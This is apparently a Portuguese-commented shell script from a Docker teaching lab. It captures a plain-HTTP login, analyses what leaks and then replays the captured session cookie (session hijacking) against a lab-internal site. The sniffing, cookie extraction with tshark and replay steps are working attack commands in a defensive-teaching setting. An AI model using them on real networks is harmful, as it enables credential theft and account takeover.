#!/bin/sh
# Módulo 1: captura um login por HTTP e mostra o que vaza
# rodar com o lab no cenário inseguro
set -e

NOME="${NOME:-m1-login-http}"
DONO="-e HOST_UID=$(id -u) -e HOST_GID=$(id -g)"

echo "== iniciando captura no firewall"
docker compose exec $DONO captura sh /captura/capturar.sh iniciar "$NOME" clientes tcp port 80

echo "== cliente-comum faz login"
docker compose exec cliente-comum sh -c '
    rm -f /tmp/cookies
    curl -s -o /dev/null -w "POST /login -> %{http_code}\n" -c /tmp/cookies \
        -A "Mozilla/5.0 (cliente-comum)" \
        -d "usuario=alice&senha=SenhaSecreta123" http://web.lab/login
    curl -s -b /tmp/cookies -A "Mozilla/5.0 (cliente-comum)" http://web.lab/area-protegida
    echo
'

echo "== parando captura"
docker compose exec $DONO captura sh /captura/capturar.sh parar

echo "== análise"
docker compose exec captura sh /captura/analisar_http.sh "/evidencias/$NOME.pcap" | tee "evidencias/$NOME-analise.txt"

echo
echo "== cliente-admin usa o cookie capturado (sequestro de sessão)"
cookie=$(docker compose exec -T captura tshark -r "/evidencias/$NOME.pcap" -Y http.set_cookie \
    -T fields -e http.set_cookie 2>/dev/null | head -1 | cut -d';' -f1)
echo "cookie: $cookie"
docker compose exec -T cliente-admin curl -s -H "Cookie: $cookie" http://web.lab/area-protegida
echo
